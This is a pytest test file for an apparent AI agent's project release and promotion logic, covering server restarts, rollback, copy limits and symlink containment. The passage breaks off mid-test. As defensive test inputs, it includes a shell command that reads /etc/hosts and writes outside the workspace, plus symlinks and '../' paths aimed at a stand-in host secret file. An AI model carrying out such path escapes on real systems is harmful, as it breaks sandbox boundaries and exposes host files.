"""§4XE (reader B + operator decision) — release, verify_release and promotion against the §4XD server states.

B-M2: the release rehearsal restarted every server BEFORE it looked at the deliverables, failed a server that was
alive but still starting, and on any failure stopped EVERY project server. B-M3: `verify_release` (a READ any task
turn may call) ran that rehearsal — it restarted production. B-M4: both blocked the event loop. B-M5 + the
operator's decision (after review r1: moving broke servers and other owners' files): a promotion COPIES — each
promoted server's whole folder and the files the conversation wrote — into the project folder (layout kept); the
servers follow the copy (a failed start restarts the original); originals are never touched; links never followed.

Each test drives the real tools (`manage_projects`, `run`, `file_system`) over the real services supervisor on the
§4XD fake sandbox.
"""
from __future__ import annotations

import json
import os
import sys
import threading
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent))

from ghost_agent.core import request_scope as RS  # noqa: E402
from ghost_agent.memory.run_registry import registry_for  # noqa: E402
from ghost_agent.sandbox import services as S  # noqa: E402
from ghost_agent.tools import projects as P  # noqa: E402
from ghost_agent.tools import runs as R  # noqa: E402
from ghost_agent.tools.outcome import OutcomeStatus  # noqa: E402
from test_4xd_runs_x1 import CMD, Switch, _Container, _ctx, _sandbox, _services, _start  # noqa: E402


@pytest.fixture
def scope():
    toks = []

    def _set(ctx, origin="owner"):
        toks.append(RS.install(RS.RequestScope(conversation_key=ctx.conversation_key,
                                               project_id=ctx.current_project_id, origin=origin, context=ctx)))
    yield _set
    for t in reversed(toks):
        RS.reset(t)


@pytest.fixture(autouse=True)
def _fast(monkeypatch):
    monkeypatch.setattr(S.time, "sleep", lambda s: None)
    monkeypatch.setattr(P, "_rehearsal_sleep", lambda s: None, raising=False)


class NoConvDir(Switch):
    """The §4XD Switch, where a conversation's ``projects/c-<hash>`` folder does not exist (as in the container:
    a conversation's server runs from /workspace)."""

    def __call__(self, cmd):
        if cmd.startswith("test -d") and "/projects/c-" in cmd:
            return ("", 1)
        return super().__call__(cmd)


class Spy:
    """Every start / restart / stop / stop_all the services supervisor is asked for, with the thread it ran on."""

    def __init__(self, monkeypatch):
        self.calls = []
        self.threads = []
        for name in ("start", "restart", "stop", "stop_all"):
            real = getattr(S.ServiceSupervisor, name)

            def wrap(self_, *a, _real=real, _name=name, **k):
                self.calls.append((_name, a[0] if a else None))
                return _real(self_, *a, **k)
            monkeypatch.setattr(S.ServiceSupervisor, name, wrap)
        real_list = S.ServiceSupervisor.list_entries

        def listing(self_, *a, **k):
            self.threads.append(threading.current_thread() is threading.main_thread())
            return real_list(self_, *a, **k)
        monkeypatch.setattr(S.ServiceSupervisor, "list_entries", listing)


def _project(tmp_path, *, deliverable=True):
    from ghost_agent.memory.projects import ProjectStore
    store = ProjectStore(tmp_path / "pmem", sandbox_root=tmp_path / "ws")
    pid = store.create_project("Web")
    ws = Path(store.get_project(pid)["workspace_dir"])
    ws.mkdir(parents=True, exist_ok=True)
    (ws / "server.js").write_text("// app\n")
    tid = store.add_task(pid, "build the server")
    if deliverable:
        store.register_file_artifact(tid, "server.js")
    store.update_task(tid, status="DONE")
    return store, pid


def _make_dead(tmp_path, key):
    """The entry's process went with an old container (a rebuild): its stamp names another generation."""
    p = tmp_path / "ws" / ".services" / "registry.json"
    reg = json.loads(p.read_text())
    reg[key]["container_id"] = "old:2026-01-01T00:00:00Z"
    p.write_text(json.dumps(reg))


def _key(tmp_path, name):
    return next(k for k in _services(tmp_path) if k.endswith(":" + name))


# ---------------------------------------------------------------- B-M2: deliverables before anything restarts

async def test_a_missing_deliverable_fails_the_release_before_any_server_is_touched(tmp_path, scope, monkeypatch):
    """Fails where the rehearsal restarted the running server, then the failure stopped it."""
    store, pid = _project(tmp_path)
    (Path(store.get_project(pid)["workspace_dir"]) / "server.js").unlink()
    c = _ctx(tmp_path, sandbox=_sandbox(tmp_path), pid=pid, store=store)
    scope(c)
    assert (await _start(c, name="api")).status is OutcomeStatus.OK
    tok = _services(tmp_path)[_key(tmp_path, "api")]["token"]
    spy = Spy(monkeypatch)
    out = await P.tool_manage_projects(c, action="release", directions="A usage runbook for the user, long enough.")
    assert "FAILED" in str(out) and "server.js" in str(out)
    assert spy.calls == []                                            # nothing restarted, nothing stopped
    assert _services(tmp_path)[_key(tmp_path, "api")]["token"] == tok
    assert "running" in str(await R.tool_run(c, action="status", name="api"))


# ---------------------------------------------------------------- B-M2: a slow server gets its wait

async def test_a_slow_server_passes_the_rehearsal_after_a_wait(tmp_path, scope, monkeypatch):
    """Fails where a server alive but not listening 6 s after its restart failed the release (and was stopped)."""
    store, pid = _project(tmp_path)
    h = Switch()
    c = _ctx(tmp_path, sandbox=_sandbox(tmp_path, h), pid=pid, store=store)
    scope(c)
    assert (await _start(c, name="web")).status is OutcomeStatus.OK
    h.listens = False                         # the restart is slow: nothing answers for the first few seconds
    waited = []

    def sleep(s):
        waited.append(s)
        if len(waited) == 3:
            h.listens = True                  # …then it listens
    monkeypatch.setattr(P, "_rehearsal_sleep", sleep, raising=False)
    out = json.loads(await P.tool_manage_projects(c, action="release",
                                                  directions="A usage runbook for the user, long enough."))
    assert out.get("status") == "RELEASED", out
    assert len(waited) == 3 and sum(waited) <= P.REHEARSAL_LISTEN_WAIT_S
    assert _key(tmp_path, "web") in _services(tmp_path)
    assert "running" in str(await R.tool_run(c, action="status", name="web"))


async def test_a_server_that_never_listens_fails_after_the_whole_wait(tmp_path, scope, monkeypatch):
    store, pid = _project(tmp_path)
    h = Switch()
    c = _ctx(tmp_path, sandbox=_sandbox(tmp_path, h), pid=pid, store=store)
    scope(c)
    assert (await _start(c, name="web")).status is OutcomeStatus.OK
    h.listens = False
    waited = []
    monkeypatch.setattr(P, "_rehearsal_sleep", waited.append, raising=False)
    out = str(await P.tool_manage_projects(c, action="release", directions="A usage runbook for the user, long."))
    assert "FAILED" in out and "it was running before the release" in out
    assert sum(waited) == pytest.approx(P.REHEARSAL_LISTEN_WAIT_S)
    assert _key(tmp_path, "web") in _services(tmp_path)              # kept (alive), not stopped by the release


# ---------------------------------------------------------------- B-M2: a failed release leaves servers as they were

async def test_a_failed_release_stops_only_what_it_started_anew(tmp_path, scope, monkeypatch):
    """`api` ran before the release, `old` had ended (a rebuild), `web`'s restart fails. Fails where the failure
    path stopped EVERY project server."""
    store, pid = _project(tmp_path)
    c = _ctx(tmp_path, sandbox=_sandbox(tmp_path), pid=pid, store=store)
    scope(c)
    for n in ("api", "old", "web"):
        assert (await _start(c, name=n)).status is OutcomeStatus.OK
    _make_dead(tmp_path, _key(tmp_path, "old"))
    real = S.ServiceSupervisor.restart

    def restart(self_, name, *a, **k):
        if str(name).endswith(":web"):
            return "Error: web would not come back"
        return real(self_, name, *a, **k)
    monkeypatch.setattr(S.ServiceSupervisor, "restart", restart)
    out = str(await P.tool_manage_projects(c, action="release", directions="A usage runbook for the user, long."))
    assert "FAILED" in out and "web would not come back" in out
    assert "old: stopped again" in out
    regs = _services(tmp_path)
    assert _key(tmp_path, "api") in regs                              # ran before → keeps running
    assert "running" in str(await R.tool_run(c, action="status", name="api"))
    sup = S.get_service_supervisor(c.sandbox_manager)
    old = regs.get(next((k for k in regs if k.endswith(":old")), ""), None)
    assert old is None or sup._entry_state(old) is not True           # started anew by the release → not left up


# ---------------------------------------------------------------- B-M3: verify_release is a read

async def test_verify_release_starts_restarts_and_stops_nothing(tmp_path, scope, monkeypatch):
    """Fails where verify_release restarted every service of the released project (a READ any task turn calls)."""
    store, pid = _project(tmp_path)
    c = _ctx(tmp_path, sandbox=_sandbox(tmp_path), pid=pid, store=store)
    scope(c)
    for n in ("api", "old"):
        assert (await _start(c, name=n)).status is OutcomeStatus.OK
    store.update_project(pid, status="RELEASED")
    store.set_release(pid, {"services": [{"name": "api"}, {"name": "old"}], "version": 1})
    _make_dead(tmp_path, _key(tmp_path, "old"))
    before = {k: v["token"] for k, v in _services(tmp_path).items()}
    spy = Spy(monkeypatch)
    out = json.loads(await P.tool_manage_projects(c, action="verify_release", project_id=pid))
    assert spy.calls == []
    assert {k: v["token"] for k, v in _services(tmp_path).items()} == before
    assert out["healthy"] is False
    assert "old: ENDED" in out["rehearsal"] and "`run restart name=old`" in out["rehearsal"]
    assert "api: running" in out["rehearsal"]
    assert P.action_class("verify_release", {}) == "read"


async def test_verify_release_of_a_healthy_release(tmp_path, scope, monkeypatch):
    store, pid = _project(tmp_path)
    c = _ctx(tmp_path, sandbox=_sandbox(tmp_path), pid=pid, store=store)
    scope(c)
    assert (await _start(c, name="api")).status is OutcomeStatus.OK
    store.update_project(pid, status="RELEASED")
    store.set_release(pid, {"services": [{"name": "api"}], "version": 1})
    spy = Spy(monkeypatch)
    out = json.loads(await P.tool_manage_projects(c, action="verify_release", project_id=pid))
    assert out["healthy"] is True and spy.calls == []


# ---------------------------------------------------------------- B-M4: off the event loop

async def test_release_and_verify_read_the_sandbox_off_the_event_loop(tmp_path, scope, monkeypatch):
    """Fails where the rehearsal's docker execs and waits ran on the event loop (every other request froze)."""
    store, pid = _project(tmp_path)
    c = _ctx(tmp_path, sandbox=_sandbox(tmp_path), pid=pid, store=store)
    scope(c)
    assert (await _start(c, name="api")).status is OutcomeStatus.OK
    spy = Spy(monkeypatch)
    out = json.loads(await P.tool_manage_projects(c, action="release", directions="A usage runbook for the user, ok."))
    assert out.get("status") == "RELEASED"
    assert spy.threads and not any(spy.threads)
    spy.threads.clear()
    await P.tool_manage_projects(c, action="verify_release", project_id=pid)
    assert spy.threads and not any(spy.threads)


# ---------------------------------------------------------------- operator decision: promotion moves the files

async def _write(c, path, text="x\n"):
    from ghost_agent.tools.file_system import tool_file_system
    r = await tool_file_system(operation="write", sandbox_dir=c.sandbox_dir, path=path, content=text)
    assert getattr(getattr(r, "status", None), "value", "ok") in ("ok", "partial") or "SUCCESS" in str(r), str(r)


def _conv_ctx(tmp_path, conv="conv9"):
    from ghost_agent.memory.projects import ProjectStore
    store = ProjectStore(tmp_path / "pmem", sandbox_root=tmp_path / "ws")
    (tmp_path / "ws").mkdir(exist_ok=True)
    c = _ctx(tmp_path, sandbox=_sandbox(tmp_path, NoConvDir()), conv=conv, store=store)
    c.sandbox_dir = tmp_path / "ws"
    return store, c


APP_CMD = "cd /workspace/app && python3 -m http.server $PORT"


def _app(ws, files=("main.py", "lib/util.py")):
    for f in files:
        (ws / "app" / f).parent.mkdir(parents=True, exist_ok=True)
        (ws / "app" / f).write_text(f"# {f}\n")


def _spy_start_dirs(ws, monkeypatch):
    """What the project's copy of each start's folder held when the start ran."""
    seen = []
    real = S.ServiceSupervisor.start

    def start(self_, name, command, *a, **k):
        if "/workspace/projects/" in str(command) + str(k.get("workdir") or ""):
            d = ws / "projects" / str(k.get("project_id")) / "app"
            seen.append(sorted(str(p.relative_to(d)) for p in d.rglob("*") if p.is_file()) if d.is_dir() else [])
        return real(self_, name, command, *a, **k)
    monkeypatch.setattr(S.ServiceSupervisor, "start", start)
    return seen


def _tree(d):
    return {str(p.relative_to(d)): p.read_text() for p in sorted(d.rglob("*")) if p.is_file()}


async def test_promotion_copies_the_servers_whole_folder_and_the_server_runs_from_the_copy(tmp_path, scope,
                                                                                          monkeypatch):
    """r1 D2: `app/` came from a clone (no record) and the chat edited ONE file. Fails where the promotion moved that
    one file (the folder split) and restarted the server in a project folder without its code."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    ws = tmp_path / "ws"
    _app(ws)                                                         # cloned / generated: never recorded
    (ws / "app" / "uploads").mkdir()                                 # an empty folder the server writes into
    await _write(c, "app/config.py", "PORT=1\n")                     # the only recorded write
    await _write(c, "notes.md", "n\n")                               # a written file outside the server's folder
    (ws / "other.txt").write_text("someone else's\n")                # another owner's file, never recorded here
    (ws / "seen.txt").write_text("read me\n")
    from ghost_agent.tools.file_system import tool_file_system
    await tool_file_system(operation="read", sandbox_dir=c.sandbox_dir, path="seen.txt")
    r = await R.tool_run(c, action="start", name="api", command=APP_CMD, where="workspace", lifetime="server")
    assert r.status is OutcomeStatus.OK
    port = _services(tmp_path)[_key(tmp_path, "api")]["port"]
    before = _tree(ws)
    at_start = _spy_start_dirs(ws, monkeypatch)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Dashboard"))
    pid = res["promoted"]
    pdir = ws / "projects" / pid
    assert at_start == [["config.py", "lib/util.py", "main.py"]]      # the WHOLE folder was there at its start
    ent = _services(tmp_path)[f"{pid}:api"]
    assert ent["command"].startswith(f"cd /workspace/projects/{pid}/app && ") and ent["port"] == port
    assert "now belong to the project" in res["runs"] and "runs from the project's copy" in res["runs"]
    # live check 12-10: the RUN ROW names the copy too (run status shows it; run restart rebuilds from it)
    row = registry_for(c).live_by_name(f"project:{pid}", "api")
    assert row is not None and str(row["command"]).startswith(f"cd /workspace/projects/{pid}/app && ")
    assert _tree(pdir / "app") == {"config.py": "PORT=1\n", "lib/util.py": "# lib/util.py\n",
                                   "main.py": "# main.py\n"}
    assert (pdir / "notes.md").read_text() == "n\n" and (pdir / "app" / "uploads").is_dir()
    assert not (pdir / "other.txt").exists() and not (pdir / "seen.txt").exists()
    after = {k: v for k, v in _tree(ws).items() if not k.startswith(("projects/", ".services/"))}
    assert after == {k: v for k, v in before.items() if not k.startswith(("projects/", ".services/"))}  # untouched
    assert res["copied_folders"] == ["app"] and res["copied_files"] == ["notes.md"]
    assert res["files_read_only"] == ["seen.txt"]
    changes = sorted(store.list_changes(pid), key=lambda e: e.get("num") or 0)
    assert changes and changes[0]["num"] == 1
    assert set(changes[0]["added"]) == {"app/config.py", "app/lib/util.py", "app/main.py", "notes.md"}
    assert "copied 1 folder(s)" in changes[0]["summary"] and "originals are untouched" in changes[0]["summary"]
    from ghost_agent.core.task_deliverable import deliverable_problem
    assert not deliverable_problem(str(pdir), "Polish the dashboard → app/main.py")


async def test_a_refused_server_and_its_files_stay_untouched(tmp_path, scope, monkeypatch):
    """r1 D1: the move was refused (state unknown) — fails where its folder's files were moved away anyway."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    ws = tmp_path / "ws"
    _app(ws)
    await _write(c, "app/config.py", "PORT=1\n")                     # the chat's own write in the server's folder
    assert (await R.tool_run(c, action="start", name="api", command=APP_CMD, where="workspace",
                             lifetime="server")).status is OutcomeStatus.OK
    key = _key(tmp_path, "api")
    monkeypatch.setattr(S.ServiceSupervisor, "move_stop", lambda self, *a, **k: {
        "ok": False, "why": "its state is unknown (the sandbox did not answer) — not touched"})
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Refused"))
    pid = res["promoted"]
    assert _services(tmp_path)[key]["command"] == APP_CMD and not key.startswith(pid)
    assert _tree(ws / "app") == {"config.py": "PORT=1\n", "lib/util.py": "# lib/util.py\n",
                                 "main.py": "# main.py\n"}                        # the original, untouched
    assert _tree(ws / "projects" / pid / "app") == {"config.py": "PORT=1\n"}    # only the chat's file was copied
    assert "state is unknown" in res["runs"]


async def test_a_server_in_an_unknown_state_is_not_touched(tmp_path, scope, monkeypatch):
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    assert (await R.tool_run(c, action="start", name="api", command=APP_CMD, where="workspace",
                             lifetime="server")).status is OutcomeStatus.OK
    spy = Spy(monkeypatch)
    monkeypatch.setattr(S.ServiceSupervisor, "_entry_state", lambda self, e, **k: None)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Unknown"))
    assert "stays with the conversation (its state is unknown" in res["runs"]
    assert [x for x in spy.calls if x[0] in ("stop", "start", "restart")] == []
    assert not (tmp_path / "ws" / "projects" / res["promoted"] / "app").exists()


async def test_a_root_server_with_a_relative_cd_runs_from_the_copy_of_its_folder(tmp_path, scope, monkeypatch):
    """r1 D3: workdir /workspace, `cd app && …`, the chat wrote only notes.md at the root. Fails where the server
    restarted in the empty project folder (no app/ there)."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    ws = tmp_path / "ws"
    _app(ws)
    await _write(c, "notes.md", "n\n")
    assert (await R.tool_run(c, action="start", name="api", command="cd app && python3 -m http.server $PORT",
                             where="workspace", lifetime="server")).status is OutcomeStatus.OK
    at_start = _spy_start_dirs(ws, monkeypatch)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="RelCd"))
    pid = res["promoted"]
    ent = _services(tmp_path)[f"{pid}:api"]
    assert ent["workdir"] == f"/workspace/projects/{pid}" and ent["command"].startswith("cd app")
    assert at_start == [["lib/util.py", "main.py"]]
    assert (ws / "app" / "main.py").is_file() and (ws / "notes.md").is_file()


async def test_a_server_running_from_the_workspace_root_stays(tmp_path, scope):
    store, c = _conv_ctx(tmp_path)
    scope(c)
    await _write(c, "app.py")
    assert (await _start(c, name="api")).status is OutcomeStatus.OK
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Root"))
    pid = res["promoted"]
    assert "stays with the conversation (it runs from the workspace root)" in res["runs"]
    assert registry_for(c).live_by_name("conversation:conv9", "api") is not None
    assert (tmp_path / "ws" / "app.py").is_file() and (tmp_path / "ws" / "projects" / pid / "app.py").is_file()
    assert res["copied_files"] == ["app.py"]


@pytest.mark.parametrize("cmd,follows", [
    ("cd /workspace/app && python3 -m http.server $PORT --directory /workspace/app/static", True),
    ("python3 -m http.server --directory /workspace/app $PORT", False),     # runs from the root: stays
    ("python3 /workspace/app/main.py --port $PORT", False),                  # runs from the root: stays
    ("cd /workspace/app; python3 -m http.server $PORT", False),              # (`;` cd: runs from the root)
])
async def test_every_path_of_the_copied_folder_in_the_command_points_at_the_copy(tmp_path, scope, cmd, follows):
    """r1 D6: only a leading `cd X &&` was rewritten — fails where a server followed with `/workspace/app` left in
    its command (or a root server was moved at all)."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    ws = tmp_path / "ws"
    await _write(c, "app/main.py")
    await _write(c, "app/static/index.html")
    await _write(c, "app2/x.py")
    cmd = cmd + " --log /workspace/app2/x.log"                                  # a longer name: never rewritten
    assert (await R.tool_run(c, action="start", name="api", command=cmd, where="workspace",
                             lifetime="server")).status is OutcomeStatus.OK
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Abs"))
    pid = res["promoted"]
    regs = _services(tmp_path)
    if follows:
        ent = regs[f"{pid}:api"]
        left = ent["command"].replace(f"/workspace/projects/{pid}/app", "")
        assert "/workspace/app/" not in left and "/workspace/app " not in left and "/workspace/app2/x.log" in left
        assert (ws / "projects" / pid / "app" / "static" / "index.html").is_file()
    else:
        assert f"{pid}:api" not in regs and "it runs from the workspace root" in res["runs"]
    assert (ws / "app" / "main.py").is_file() and (ws / "app" / "static" / "index.html").is_file()


async def test_a_failed_start_from_the_copy_restarts_the_original(tmp_path, scope, monkeypatch):
    """Operator: the start from the copy fails — the ORIGINAL is restarted under the conversation, same port."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    assert (await R.tool_run(c, action="start", name="api", command=APP_CMD, where="workspace",
                             lifetime="server", port=8105)).status is OutcomeStatus.OK      # (not the first free)
    key = _key(tmp_path, "api")
    port = _services(tmp_path)[key]["port"]
    assert port == 8105
    row0 = registry_for(c).live_by_name("conversation:conv9", "api")
    real = S.ServiceSupervisor.start

    def start(self_, name, command, *a, **k):
        if "/workspace/projects/" in command:
            return "Error: Service 'api' crashed at start (missing module)"
        return real(self_, name, command, *a, **k)
    monkeypatch.setattr(S.ServiceSupervisor, "start", start)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Rollback"))
    pid = res["promoted"]
    regs = _services(tmp_path)
    assert f"{pid}:api" not in regs
    assert regs[key]["command"] == APP_CMD and regs[key]["port"] == port
    assert regs[key]["token"] != row0["backend_token"]                          # started again
    row = registry_for(c).live_by_name("conversation:conv9", "api")
    assert row is not None and row["backend_token"] == regs[key]["token"]      # the row follows it
    assert "rolled back" in res["runs"] and "the original runs again under the conversation" in res["runs"]


async def test_a_copy_that_fails_after_the_stop_restarts_the_original(tmp_path, scope, monkeypatch):
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    assert (await R.tool_run(c, action="start", name="api", command=APP_CMD, where="workspace",
                             lifetime="server")).status is OutcomeStatus.OK
    key = _key(tmp_path, "api")
    monkeypatch.setattr(P.PromotionCopy, "copy_folder", lambda self, w: "the disk is full")
    starts = []
    real = S.ServiceSupervisor.start

    def start(self_, name, command, *a, **k):
        starts.append(command)
        return real(self_, name, command, *a, **k)
    monkeypatch.setattr(S.ServiceSupervisor, "start", start)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Full"))
    assert starts == [APP_CMD]                         # nothing started from the (missing) copy; the original again
    regs = _services(tmp_path)
    assert key in regs and regs[key]["command"] == APP_CMD
    assert not any(k.startswith(res["promoted"]) for k in regs)
    assert "its folder was not copied: the disk is full" in res["runs"]
    assert registry_for(c).live_by_name("conversation:conv9", "api") is not None


@pytest.mark.parametrize("bound", [("PROMOTION_COPY_MAX_FILES", 2), ("PROMOTION_COPY_MAX_BYTES", 20)])
async def test_a_folder_over_the_copy_bound_is_not_copied_and_its_server_stays(tmp_path, scope, monkeypatch, bound):
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws", files=("a.py", "b.py", "c.py"))                     # 3 files, 24 bytes
    assert (await R.tool_run(c, action="start", name="api", command=APP_CMD, where="workspace",
                             lifetime="server")).status is OutcomeStatus.OK
    monkeypatch.setattr(P, bound[0], bound[1])
    spy = Spy(monkeypatch)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Big"))
    assert "over the promotion's copy bound" in res["runs"] and "stays with the conversation" in res["runs"]
    assert [x for x in spy.calls if x[0] in ("stop", "start")] == []              # nothing stopped
    assert not (tmp_path / "ws" / "projects" / res["promoted"] / "app").exists()


async def test_a_link_or_a_path_outside_is_never_followed(tmp_path, scope):
    store, c = _conv_ctx(tmp_path)
    scope(c)
    ws = tmp_path / "ws"
    outside = tmp_path / "host_secret.txt"
    outside.write_text("host\n")
    os.symlink(outside, ws / "link.txt")
    (tmp_path / "hostdir").mkdir()
    (tmp_path / "hostdir" / "f.py").write_text("host\n")
    os.symlink(tmp_path / "hostdir", ws / "sub")
    _app(ws)
    os.symlink(outside, ws / "app" / "secret.txt")                       # a link INSIDE a server's folder
    for rel in ("link.txt", "sub/f.py", "../host_secret.txt", "deleted.txt"):    # deleted.txt: gone since
        store.note_workspace_path("conversation:conv9", rel, "write")
    assert (await R.tool_run(c, action="start", name="api", command=APP_CMD, where="workspace",
                             lifetime="server")).status is OutcomeStatus.OK
    assert (await R.tool_run(c, action="start", name="hosty", command="cd /workspace/sub && python3 -m http.server "
                             "$PORT", where="workspace", lifetime="server")).status is OutcomeStatus.OK
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Linky"))
    pid = res["promoted"]
    pdir = ws / "projects" / pid
    skipped = "\n".join(res.get("not_copied") or [])
    assert "link.txt (a link — never followed)" in skipped
    assert "app/secret.txt" not in skipped        # r4 F1: a link out of /workspace is recreated (its text), not read
    assert "sub/f.py (outside the workspace or behind a link — never followed)" in skipped
    assert "deleted.txt" not in skipped
    assert "hosty" in res["runs"] and "never followed" in res["runs"]          # a server whose folder is a link
    assert not (pdir / "sub").exists() and not (pdir / "link.txt").exists()
    assert os.path.islink(pdir / "app" / "secret.txt") and os.readlink(pdir / "app" / "secret.txt") == str(outside)
    assert (pdir / "app" / "main.py").is_file()
    assert outside.read_text() == "host\n" and (tmp_path / "hostdir" / "f.py").read_text() == "host\n"
    assert os.path.islink(ws / "link.txt") and os.path.islink(ws / "app" / "secret.txt")


def test_a_file_swapped_for_a_link_during_the_copy_undoes_the_folder(tmp_path, monkeypatch):
    """The sandbox can swap a file between the listing and its copy: the copy refuses it (never followed) and what
    this folder's copy made so far is removed — a server never starts from a partial copy."""
    from ghost_agent.memory.projects import ProjectStore
    store = ProjectStore(tmp_path / "pmem", sandbox_root=tmp_path / "ws")
    pid = store.create_project("P")
    ws = tmp_path / "ws"
    _app(ws, files=("a.py", "b.py"))
    files = P.PromotionCopy(store, "k", pid)
    real = P.PromotionCopy._list_folder

    calls = []

    def listing(self, wrel):
        out = real(self, wrel)
        calls.append(wrel)
        if len(calls) < 2:                                           # (the first listing is the plan)
            return out
        (ws / "app" / "b.py").unlink()
        (tmp_path / "host.txt").write_text("host\n")
        os.symlink(tmp_path / "host.txt", ws / "app" / "b.py")
        return out
    monkeypatch.setattr(P.PromotionCopy, "_list_folder", listing)
    why = files.copy_folder("app")
    assert why and "the folder was not copied" in why
    assert not (ws / "projects" / pid / "app" / "a.py").exists() and files.copied == [] and files.folders == []
    assert (tmp_path / "host.txt").read_text() == "host\n"


async def test_a_rebuild_ended_server_is_listed_with_where_to_start_it(tmp_path, scope):
    """Fails where a promotion skipped the conversation's ended servers silently (reader B m2)."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    await _write(c, "app.py")
    assert (await R.tool_run(c, action="start", name="old", command=APP_CMD + " --bind 0.0.0.0", where="workspace",
                             lifetime="server")).status is OutcomeStatus.OK
    assert (await _start(c, name="web")).status is OutcomeStatus.OK
    c.sandbox_manager.container = _Container("c2", "2026-12-09T12:00:00Z")      # the sandbox was rebuilt
    await R.reconcile(c)
    assert registry_for(c).live_by_name("conversation:conv9", "web") is None
    assert (await R.tool_run(c, action="start", name="site", command=APP_CMD, where="workspace",
                             lifetime="server")).status is OutcomeStatus.OK
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="After rebuild"))
    pid = res["promoted"]
    runs = res["runs"]
    assert "web (" in runs and "it stays with the conversation — `run restart name=web` there" in runs
    assert ("old (" in runs and "its folder was copied to the project — start it there" in runs
            and f"cd /workspace/projects/{pid}/app && " in runs)


async def test_an_old_row_without_its_workdir_follows_from_its_recorded_folder(tmp_path, scope):
    """A row without `svc_workdir` (an old one): the folder its service entry records decides. Fails where such a
    row was started in the EMPTY project folder (reader A minor)."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    assert (await _start(c, name="api")).status is OutcomeStatus.OK
    reg = registry_for(c)
    row = reg.live_by_name("conversation:conv9", "api")
    reg.set_meta(row["run_id"], svc_workdir=None)
    p = tmp_path / "ws" / ".services" / "registry.json"
    regj = json.loads(p.read_text())
    regj[_key(tmp_path, "api")]["workdir"] = "/workspace/app"
    p.write_text(json.dumps(regj))
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Old chat"))
    pid = res["promoted"]
    assert _services(tmp_path)[f"{pid}:api"]["workdir"] == f"/workspace/projects/{pid}/app"
    assert (tmp_path / "ws" / "projects" / pid / "app" / "main.py").is_file()


async def test_a_root_shell_write_is_recorded_for_the_conversation(tmp_path, scope):
    """`execute` from the workspace root writing `out.txt`: the conversation's file (copied by a promotion)."""
    from ghost_agent.tools.execute import _note_execute_project_writes
    from ghost_agent.tools.outcome import ToolOutcome
    store, c = _conv_ctx(tmp_path)
    scope(c)
    (tmp_path / "ws" / "out.txt").write_text("hi\n")
    _note_execute_project_writes({"command": "echo hi > out.txt && cat /etc/hosts > ../escape.txt",
                                  "sandbox_dir": tmp_path / "ws"}, ToolOutcome.ok("hi"))
    assert store.workspace_paths("conversation:conv9") == {"out.txt": {"write"}}


async def test_a_shell_write_after_a_leading_cd_is_recorded_where_it_landed(tmp_path, scope):
    """r1 D4: `cd sub && echo x > out.txt` writes sub/out.txt — fails where the ROOT out.txt (another owner's) was
    recorded, and a promotion took it."""
    from ghost_agent.tools.execute import _note_execute_project_writes
    from ghost_agent.tools.outcome import ToolOutcome
    store, c = _conv_ctx(tmp_path)
    scope(c)
    ws = tmp_path / "ws"
    (ws / "out.txt").write_text("someone else's\n")
    (ws / "sub").mkdir()
    (ws / "sub" / "out.txt").write_text("mine\n")
    _note_execute_project_writes({"command": "cd sub && echo x > out.txt", "sandbox_dir": ws}, ToolOutcome.ok(""))
    assert store.workspace_paths("conversation:conv9") == {"sub/out.txt": {"write"}}
    _note_execute_project_writes({"command": "cd sub; echo x > out.txt", "sandbox_dir": ws}, ToolOutcome.ok(""))
    _note_execute_project_writes({"command": "cd /workspace/sub && echo x > ./out.txt && cd .. && echo y > out.txt",
                                  "sandbox_dir": ws}, ToolOutcome.ok(""))
    assert store.workspace_paths("conversation:conv9") == {"sub/out.txt": {"write"}}   # a later cd: unknown
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Right"))
    pid = res["promoted"]
    assert (ws / "projects" / pid / "sub" / "out.txt").read_text() == "mine\n"
    assert not (ws / "projects" / pid / "out.txt").exists() and (ws / "out.txt").read_text() == "someone else's\n"


def test_reads_are_evicted_before_writes(tmp_path):
    """r1 D5: a burst of reads evicted the write rows (the copy list) — the bound now drops reads first."""
    from ghost_agent.memory.projects import ProjectStore
    store = ProjectStore(tmp_path / "pmem", sandbox_root=tmp_path / "ws")
    store.WORKSPACE_PATHS_PER_OWNER = 3
    store.note_workspace_path("conversation:k", "w.py", "write")
    for i in range(5):
        store.note_workspace_path("conversation:k", f"r{i}.txt", "read")
    rows = store.workspace_paths("conversation:k")
    assert rows["w.py"] == {"write"} and len(rows) == 3
    for i in range(4):
        store.note_workspace_path("conversation:k", f"w{i}.py", "write")
    rows = store.workspace_paths("conversation:k")
    assert len(rows) == 3 and all(k == {"write"} for k in rows.values()) and "w.py" not in rows


async def test_a_dead_server_follows_its_copied_folder(tmp_path, scope):
    """A server read dead at the promotion (its process went) is re-keyed into the project with its folder's copy
    and its command pointing there; a dead ROOT server stays."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    ws = tmp_path / "ws"
    (ws / "site").mkdir()
    (ws / "site" / "index.html").write_text("<h1>x</h1>\n")             # not recorded: only the folder copy has it
    r = await R.tool_run(c, action="start", name="site", command="cd /workspace/site && python3 -m http.server $PORT",
                         where="workspace", lifetime="server")
